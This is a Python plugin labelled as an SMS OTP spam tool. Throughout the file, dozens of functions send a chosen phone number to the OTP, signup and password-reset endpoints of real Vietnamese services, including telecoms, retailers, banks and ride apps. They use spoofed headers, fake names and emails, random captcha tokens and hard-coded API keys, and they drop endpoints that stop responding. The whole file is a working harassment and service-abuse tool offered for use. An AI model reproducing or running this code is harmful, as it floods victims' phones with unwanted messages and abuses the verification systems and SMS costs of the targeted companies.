from app.core.index import *
import requests
import concurrent.futures
import time
import random
import re
import json
import string
from datetime import datetime
des = {
    'version': "4.0.0",
    'credits': "taipham",
    'description': "Spam SMS OTP bằng nhiều API khác nhau (hơn 100 API)",
    'category': "Spam",
}
last_names = ['Nguyễn', 'Trần', 'Lê', 'Phạm', 'Võ', 'Hoàng', 'Đặng', 'Bùi', 'Đỗ', 'Hồ', 'Ngô', 'Dương']
middle_names = ['Vân', 'Thị', 'Quang', 'Hoàng', 'Anh', 'Thanh', 'Minh', 'Hữu', 'Đức', 'Công']
first_names = ['Nam', 'Tuấn', 'Hương', 'Linh', 'Long', 'Duy', 'Khang', 'Phúc', 'Gia', 'Bảo']
def generate_random_name():
    last = random.choice(last_names)
    middle = random.choice(middle_names) if random.choice([True, False]) else ''
    first = random.choice(first_names)
    return f"{last} {middle} {first}".strip()
def generate_random_email():
    domains = ['gmail.com', 'yahoo.com', 'hotmail.com', 'outlook.com', 'zalo.me']
    name = ''.join(random.choices(string.ascii_lowercase, k=8))
    return f"{name}{random.randint(100,999)}@{random.choice(domains)}"
def generate_random_id():
    return ''.join(random.choices(string.ascii_uppercase + string.digits, k=32))
def generate_random_birthday():
    return f"{random.randint(1,28)}/{random.randint(1,12)}/{random.randint(1980,2005)}"
DEAD_APIS = set()
api_fail_count = {}
MAX_FAILS = 2
def send_otp_smart(phone, func):
    func_name = func.__name__
    if func_name in DEAD_APIS:
        return False
    try:
        result = func(phone)
        if result:
            if func_name in api_fail_count:
                api_fail_count[func_name] = 0
            return True
        else:
            api_fail_count[func_name] = api_fail_count.get(func_name, 0) + 1
            if api_fail_count[func_name] >= MAX_FAILS:
                DEAD_APIS.add(func_name)
            return False
    except:
        api_fail_count[func_name] = api_fail_count.get(func_name, 0) + 1
        if api_fail_count[func_name] >= MAX_FAILS:
            DEAD_APIS.add(func_name)
        return False
def get_active_apis(api_list):
    active = []
    for api in api_list:
        if api.__name__ not in DEAD_APIS:
            active.append(api)
    if not active:
        DEAD_APIS.clear()
        return api_list
    return active
def hide_phone(phone: str) -> str:
    if len(phone) >= 10:
        return phone[:3] + "*****" + phone[-3:]
    return phone
def normalize_phone(phone: str) -> str:
    phone = re.sub(r'[\s\-\(\)]', '', phone)
    if phone.startswith('0'):
        phone = phone[1:]
    return phone
def get_network(phone: str) -> str:
    prefixes = {
        '86': 'Viettel', '96': 'Viettel', '97': 'Viettel', '98': 'Viettel', '99': 'Viettel',
        '32': 'Viettel', '33': 'Viettel', '34': 'Viettel', '35': 'Viettel', '36': 'Viettel',
        '37': 'Viettel', '38': 'Viettel', '39': 'Viettel',
        '89': 'Mobifone', '90': 'Mobifone', '93': 'Mobifone', '70': 'Mobifone', '79': 'Mobifone',
        '88': 'Vinaphone', '91': 'Vinaphone', '94': 'Vinaphone', '83': 'Vinaphone', '84': 'Vinaphone'
    }
    for prefix, network in prefixes.items():
        if phone.startswith(prefix):
            return network
    return 'Không xác định'
def send_otp_via_sapo(sdt):
    try:
        headers = {
            'accept': '*/*',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://www.sapo.vn',
            'referer': 'https://www.sapo.vn/dang-nhap-kenh-ban-hang.html',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        data = {'phonenumber': sdt}
        r = requests.post('https://www.sapo.vn/fnb/sendotp', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_viettel_login(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json;charset=UTF-8',
            'origin': 'https://viettel.vn',
            'referer': 'https://viettel.vn/myviettel',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        json_data = {'phone': sdt, 'typeCode': 'DI_DONG', 'actionCode': 'myviettel://login_mobile', 'type': 'otp_login'}
        r = requests.post('https://viettel.vn/api/getOTPLoginCommon', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_medicare(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json',
            'origin': 'https://medicare.vn',
            'referer': 'https://medicare.vn/login',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'mobile': sdt, 'mobile_country_prefix': '84'}
        r = requests.post('https://medicare.vn/api/otp', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_tv360(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json',
            'origin': 'https://tv360.vn',
            'referer': 'https://tv360.vn/login?r=https%3A%2F%2Ftv360.vn%2F',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'msisdn': sdt}
        r = requests.post('https://tv360.vn/public/v1/auth/get-otp-login', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_dienmayxanh(sdt):
    try:
        headers = {
            'accept': '*/*',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://www.dienmayxanh.com',
            'referer': 'https://www.dienmayxanh.com/lich-su-mua-hang/dang-nhap',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        data = {'phoneNumber': sdt, 'isReSend': 'false', 'sendOTPType': '1'}
        r = requests.post('https://www.dienmayxanh.com/lich-su-mua-hang/LoginV2/GetVerifyCode', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_kingfoodmart(sdt):
    try:
        headers = {
            'accept': '*/*',
            'content-type': 'application/json',
            'domain': 'kingfoodmart',
            'origin': 'https://kingfoodmart.com',
            'referer': 'https://kingfoodmart.com/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {
            'operationName': 'SendOtp',
            'variables': {'input': {'phone': sdt, 'captchaSignature': generate_random_id()}},
            'query': 'mutation SendOtp($input: SendOtpInput!) { sendOtp(input: $input) { otpTrackingId __typename } }'
        }
        r = requests.post('https://api.onelife.vn/v1/gateway/', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_mocha(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'origin': 'https://video.mocha.com.vn',
            'referer': 'https://video.mocha.com.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        params = {'msisdn': sdt, 'languageCode': 'vi'}
        r = requests.post('https://apivideo.mocha.com.vn/onMediaBackendBiz/mochavideo/getOtp', params=params, headers=headers, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_fptplay_register(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json; charset=UTF-8',
            'origin': 'https://fptplay.vn',
            'referer': 'https://fptplay.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-did': generate_random_id()
        }
        json_data = {'phone': sdt, 'country_code': 'VN', 'client_id': 'vKyPNd1iWHodQVknxcvZoWz74295wnk8'}
        r = requests.post('https://api.fptplay.net/api/v7.1_w/user/otp/register_otp', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_fptplay_reset(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json; charset=UTF-8',
            'origin': 'https://fptplay.vn',
            'referer': 'https://fptplay.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-did': generate_random_id()
        }
        json_data = {'phone': sdt, 'country_code': 'VN', 'client_id': 'vKyPNd1iWHodQVknxcvZoWz74295wnk8'}
        r = requests.post('https://api.fptplay.net/api/v7.1_w/user/otp/reset_password_otp', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_vieon(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json',
            'origin': 'https://vieon.vn',
            'referer': 'https://vieon.vn/auth/?destination=/&page=/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        params = {'platform': 'web', 'ui': '012021'}
        json_data = {'username': sdt, 'country_code': 'VN', 'model': 'Windows 10', 'device_id': generate_random_id(), 'device_name': 'Edge/127', 'device_type': 'desktop', 'platform': 'web', 'ui': '012021'}
        r = requests.post('https://api.vieon.vn/backend/user/v2/register', params=params, headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_ghn(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json',
            'origin': 'https://sso.ghn.vn',
            'referer': 'https://sso.ghn.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'phone': sdt, 'type': 'register'}
        r = requests.post('https://online-gateway.ghn.vn/sso/public-api/v2/client/sendotp', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_lottemart(sdt):
    try:
        headers = {
            'accept': 'application/json',
            'content-type': 'application/json',
            'origin': 'https://www.lottemart.vn',
            'referer': 'https://www.lottemart.vn/signup?callbackUrl=https://www.lottemart.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'username': sdt, 'case': 'register'}
        r = requests.post('https://www.lottemart.vn/v1/p/mart/bos/vi_bdg/V1/mart-sms/sendotp', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_vayvnd(sdt):
    try:
        headers = {
            'accept': 'application/json',
            'content-type': 'application/json; charset=utf-8',
            'origin': 'https://vayvnd.vn',
            'referer': 'https://vayvnd.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'site-id': '3'
        }
        json_data = {'login': sdt, 'trackingId': generate_random_id()}
        r = requests.post('https://api.vayvnd.vn/v2/users/password-reset', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_shopee(sdt):
    try:
        headers = {
            'accept': 'application/json',
            'content-type': 'application/json',
            'origin': 'https://shopee.vn',
            'referer': 'https://shopee.vn/buyer/signup?next=https%3A%2F%2Fshopee.vn%2F',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-api-source': 'pc',
            'x-requested-with': 'XMLHttpRequest'
        }
        json_data = {'operation': 8, 'encrypted_phone': '', 'phone': sdt, 'supported_channels': [1,2,3,6,0,5], 'support_session': True}
        r = requests.post('https://shopee.vn/api/v4/otp/get_settings_v2', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_thegioididong(sdt):
    try:
        headers = {
            'accept': '*/*',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://www.thegioididong.com',
            'referer': 'https://www.thegioididong.com/lich-su-mua-hang/dang-nhap',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        data = {'phoneNumber': sdt, 'isReSend': 'false', 'sendOTPType': '1'}
        r = requests.post('https://www.thegioididong.com/lich-su-mua-hang/LoginV2/GetVerifyCode', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_fptshop(sdt):
    try:
        headers = {
            'accept': '*/*',
            'apptenantid': 'E6770008-4AEA-4EE6-AEDE-691FD22F5C14',
            'content-type': 'application/json',
            'order-channel': '1',
            'origin': 'https://fptshop.com.vn',
            'referer': 'https://fptshop.com.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'fromSys': 'WEBKHICT', 'otpType': '0', 'phoneNumber': sdt}
        r = requests.post('https://papi.fptshop.com.vn/gw/is/user/new-send-verification', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_winmart(sdt):
    try:
        headers = {
            'accept': 'application/json',
            'content-type': 'application/json',
            'origin': 'https://winmart.vn',
            'referer': 'https://winmart.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-api-merchant': 'WCM'
        }
        json_data = {'firstName': generate_random_name(), 'phoneNumber': sdt, 'masanReferralCode': '', 'dobDate': '2024-07-26', 'gender': 'Male'}
        r = requests.post('https://api-crownx.winmart.vn/iam/api/v1/user/register', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_vietloan(sdt):
    try:
        headers = {
            'accept': '*/*',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://vietloan.vn',
            'referer': 'https://vietloan.vn/register',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        data = {'phone': sdt, '_token': generate_random_id()}
        r = requests.post('https://vietloan.vn/register/phone-resend', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_lozi(sdt):
    try:
        headers = {
            'accept': '*/*',
            'content-type': 'application/json',
            'origin': 'https://lozi.vn',
            'referer': 'https://lozi.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-access-token': 'unknown',
            'x-city-id': '50',
            'x-lozi-client': '1'
        }
        json_data = {'countryCode': '84', 'phoneNumber': sdt}
        r = requests.post('https://mocha.lozi.vn/v1/invites/use-app', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_f88(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json',
            'origin': 'https://f88.vn',
            'referer': 'https://f88.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'FullName': generate_random_name(), 'Phone': sdt, 'DistrictCode': '024', 'ProvinceCode': '02', 'AssetType': 'Car', 'IsChoose': '1', 'ShopCode': '', 'Url': 'https://f88.vn/lp/vay-theo-luong-thu-nhap-cong-nhan', 'FormType': 1}
        r = requests.post('https://api.f88.vn/growth/webf88vn/api/v1/Pawn', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_spacet(sdt):
    try:
        headers = {
            'accept': '*/*',
            'content-type': 'application/json',
            'origin': 'https://spacet.vn',
            'referer': 'https://spacet.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        json_data = {'phone': sdt}
        r = requests.post('https://api.spacet.vn/www/user/phone', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_vinpearl(sdt):
    try:
        headers = {
            'accept': 'application/json',
            'content-type': 'application/json',
            'origin': 'https://booking.vinpearl.com',
            'referer': 'https://booking.vinpearl.com/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'channel': 'vpt', 'username': sdt, 'type': 1, 'OtpChannel': 1}
        r = requests.post('https://booking-identity-api.vinpearl.com/api/frontend/externallogin/send-otp', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_traveloka(sdt):
    try:
        if sdt.startswith('0'):
            sdt = '+84' + sdt[1:]
        headers = {
            'accept': '*/*',
            'content-type': 'application/json',
            'origin': 'https://www.traveloka.com',
            'referer': 'https://www.traveloka.com/vi-vn/explore/destination/kinh-nghiem-du-lich-ha-long-acc/148029',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-domain': 'user',
            'x-route-prefix': 'vi-vn'
        }
        json_data = {'fields': [], 'data': {'userLoginMethod': 'PN', 'username': sdt}, 'clientInterface': 'desktop'}
        r = requests.post('https://www.traveloka.com/api/v2/user/signup', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_dongplus(sdt):
    try:
        headers = {
            'accept': '*/*',
            'content-type': 'application/json',
            'origin': 'https://dongplus.vn',
            'referer': 'https://dongplus.vn/user/registration/reg1',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'mobile_phone': sdt}
        r = requests.post('https://api.dongplus.vn/api/v2/user/check-phone', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_longchau(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json',
            'order-channel': '1',
            'origin': 'https://nhathuoclongchau.com.vn',
            'referer': 'https://nhathuoclongchau.com.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-channel': 'EStore'
        }
        json_data = {'phoneNumber': sdt, 'otpType': 0, 'fromSys': 'WEBKHLC'}
        r = requests.post('https://api.nhathuoclongchau.com.vn/lccus/is/user/new-send-verification', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_galaxyplay(sdt):
    try:
        headers = {
            'accept': '*/*',
            'content-type': 'application/json;charset=UTF-8',
            'origin': 'https://galaxyplay.vn',
            'referer': 'https://galaxyplay.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        json_data = {'phone': sdt}
        r = requests.post('https://api.glxplay.io/account/phone/verify', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_emartmall(sdt):
    try:
        headers = {
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://emartmall.com.vn',
            'referer': 'https://emartmall.com.vn/index.php?route=account/register',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        data = {'mobile': sdt}
        r = requests.post('https://emartmall.com.vn/index.php?route=account/register/smsRegister', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_ahamove(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json;charset=UTF-8',
            'origin': 'https://app.ahamove.com',
            'referer': 'https://app.ahamove.com/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        json_data = {'mobile': sdt, 'country_code': 'VN', 'firebase_sms_auth': True}
        r = requests.post('https://api.ahamove.com/api/v3/public/user/login', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_viettelpay(sdt):
    try:
        headers = {
            'User-Agent': 'Viettel Money/8.8.8 (com.viettel.viettelpay; build:3; iOS 17.0.2) Alamofire/4.9.1',
            'Content-Type': 'application/json',
            'app-version': '8.8.8',
            'product': 'VIETTELPAY',
            'type-os': 'ios',
            'accept-language': 'vi'
        }
        json_data = {'identityType': 'msisdn', 'identityValue': sdt, 'type': 'REGISTER'}
        r = requests.post('https://api8.viettelpay.vn/customer/v2/accounts/register', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_xanhsm_sms(sdt):
    try:
        if sdt.startswith('0'):
            sdt = '+84' + sdt[1:]
        headers = {
            'User-Agent': 'UserApp/3.15.0 (com.gsm.customer; build:89; iOS 17.0.2) Alamofire/5.9.1',
            'Content-Type': 'application/json',
            'app-version-label': '3.15.0',
            'accept-language': 'vi',
            'platform': 'iOS'
        }
        params = {'aud': 'user_app', 'platform': 'ios'}
        json_data = {'is_forgot_password': False, 'phone': sdt, 'provider': 'VIET_GUYS'}
        r = requests.post('https://api.gsm-api.net/auth/v1/public/otp/send', params=params, headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_xanhsm_zalo(sdt):
    try:
        if sdt.startswith('0'):
            sdt = '+84' + sdt[1:]
        headers = {
            'User-Agent': 'UserApp/3.15.0 (com.gsm.customer; build:89; iOS 17.0.2) Alamofire/5.9.1',
            'Content-Type': 'application/json',
            'app-version-label': '3.15.0',
            'accept-language': 'vi',
            'platform': 'iOS'
        }
        params = {'aud': 'user_app', 'platform': 'ios'}
        json_data = {'phone': sdt, 'is_forgot_password': False, 'provider': 'ZNS_ZALO'}
        r = requests.post('https://api.gsm-api.net/auth/v1/public/otp/send', params=params, headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_popeyes(sdt):
    try:
        headers = {
            'accept': 'application/json',
            'content-type': 'application/json',
            'origin': 'https://popeyes.vn',
            'referer': 'https://popeyes.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-client': 'WebApp'
        }
        json_data = {'phone': sdt, 'firstName': generate_random_name().split()[0], 'lastName': generate_random_name().split()[-1], 'email': generate_random_email(), 'password': generate_random_id()}
        r = requests.post('https://api.popeyes.vn/api/v1/register', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_acheckin(sdt):
    try:
        headers = {
            'User-Agent': 'AppotaHome/29 CFNetwork/1474 Darwin/23.0.0',
            'Content-Type': 'application/json',
            'accept-language': 'vi-VN,vi;q=0.9'
        }
        json_data = {'operationName': 'RequestVoiceOTP', 'variables': {'phone_number': sdt, 'action': 'REGISTER', 'hash': generate_random_id()}, 'query': 'mutation RequestVoiceOTP($phone_number: String!, $action: REQUEST_VOICE_OTP_ACTION!, $hash: String!) { requestVoiceOTP(phone_number: $phone_number, action: $action, hash: $hash) }'}
        r = requests.post('https://id.acheckin.vn/api/graphql/v2/mobile', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_appota(sdt):
    try:
        headers = {
            'User-Agent': 'appota_wallet_v2/119 CFNetwork/1474 Darwin/23.0.0',
            'Content-Type': 'application/json',
            'accept-language': 'vi-VN,vi;q=0.9'
        }
        json_data = {'phone_number': sdt, 'sender': 'SMS', 'ts': int(time.time()), 'signature': generate_random_id()}
        r = requests.post('https://api.gw.ewallet.appota.com/v2/users/register/get_verify_code', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_watsons(sdt):
    try:
        headers = {
            'User-Agent': 'WTCVN/24050.8.0 (iOS/17.0.2)',
            'Content-Type': 'application/json',
            'accept-language': 'vi'
        }
        params = {'lang': 'vi'}
        json_data = {'otpTokenRequest': {'action': 'REGISTRATION', 'type': 'SMS', 'countryCode': '84', 'target': sdt}, 'defaultAddress': {'mobileNumberCountryCode': '84', 'mobileNumber': sdt}, 'mobileNumber': sdt}
        r = requests.post('https://www10.watsons.vn/api/v2/wtcvn/forms/mobileRegistrationForm/steps/wtcvn_mobileRegistrationForm_step1/validateAndPrepareNextStep', params=params, headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_hoangphuc(sdt):
    try:
        headers = {
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://hoang-phuc.com',
            'referer': 'https://hoang-phuc.com/customer/account/create/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        data = {'action_type': '1', 'tel': sdt}
        r = requests.post('https://hoang-phuc.com/advancedlogin/otp/sendotp/', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_fmcomvn(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json;charset=UTF-8',
            'origin': 'https://fm.com.vn',
            'referer': 'https://fm.com.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-apikey': 'X2geZ7rDEDI73K1vqwEGStqGtR90JNJ0K4sQHIrbUI3YISlv',
            'x-fromweb': 'true'
        }
        json_data = {'Phone': sdt, 'LatOfMap': '106', 'LongOfMap': '108', 'Browser': ''}
        r = requests.post('https://api.fmplus.com.vn/api/1.0/auth/verify/send-otp-v2', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_reebok(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json',
            'key': '63ea1845891e8995ecb2304b558cdeab',
            'origin': 'https://reebok.com.vn',
            'referer': 'https://reebok.com.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'timestamp': str(int(time.time() * 1000))
        }
        json_data = {'phoneNumber': sdt}
        r = requests.post('https://reebok-api.hsv-tech.io/client/phone-verification/request-verification', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_thefaceshop(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json',
            'key': 'c3ef5fcbab3e7ebd82794a39da791ff6',
            'origin': 'https://thefaceshop.com.vn',
            'referer': 'https://thefaceshop.com.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'timestamp': str(int(time.time() * 1000))
        }
        json_data = {'phoneNumber': sdt}
        r = requests.post('https://tfs-api.hsv-tech.io/client/phone-verification/request-verification', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_beautybox(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json',
            'key': 'ac41e98f028aa44aac947da26ceb7cff',
            'origin': 'https://beautybox.com.vn',
            'referer': 'https://beautybox.com.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'timestamp': str(int(time.time() * 1000))
        }
        json_data = {'phoneNumber': sdt}
        r = requests.post('https://beautybox-api.hsv-tech.io/client/phone-verification/request-verification', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_futabus(sdt):
    try:
        headers = {
            'accept': 'application/json',
            'content-type': 'application/json',
            'origin': 'https://futabus.vn',
            'referer': 'https://futabus.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-app-id': 'client'
        }
        json_data = {'phoneNumber': sdt, 'deviceId': generate_random_id(), 'use_for': 'LOGIN'}
        r = requests.post('https://api.vato.vn/api/authenticate/request_code', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_viettelpost(sdt):
    try:
        headers = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
            'Content-Type': 'application/x-www-form-urlencoded',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        data = {'FormRegister.FullName': generate_random_name(), 'FormRegister.Phone': sdt, 'FormRegister.Password': 'BEAUTYBOX12a@', 'FormRegister.ConfirmPassword': 'BEAUTYBOX12a@', 'ConfirmOtpType': 'Register', 'FormRegister.IsRegisterFromPhone': 'true'}
        r = requests.post('https://id.viettelpost.vn/Account/SendOTPByPhone', headers=headers, data=data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_myviettel2(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json;charset=UTF-8',
            'origin': 'https://viettel.vn',
            'referer': 'https://viettel.vn/myviettel',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        json_data = {'msisdn': sdt, 'type': 'register'}
        r = requests.post('https://viettel.vn/api/get-otp-contract-mobile', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_myviettel3(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json;charset=UTF-8',
            'origin': 'https://viettel.vn',
            'referer': 'https://viettel.vn/dang-ky',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'x-requested-with': 'XMLHttpRequest'
        }
        json_data = {'msisdn': sdt}
        r = requests.post('https://viettel.vn/api/get-otp', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
def send_otp_via_tokyolife(sdt):
    try:
        headers = {
            'accept': 'application/json, text/plain, */*',
            'content-type': 'application/json',
            'origin': 'https://tokyolife.vn',
            'referer': 'https://tokyolife.vn/',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'signature': generate_random_id(),
            'timestamp': str(int(time.time() * 1000))
        }
        json_data = {'phone_number': sdt, 'name': generate_random_name(), 'password': 'BEAUTYBOX12a@', 'email': generate_random_email(), 'birthday': '2002-03-12', 'gender': 'male'}
        r = requests.post('https://api-prod.tokyolife.vn/khachhang-api/api/v1/auth/register', headers=headers, json=json_data, timeout=3)
        return r.status_code == 200
    except:
        return False
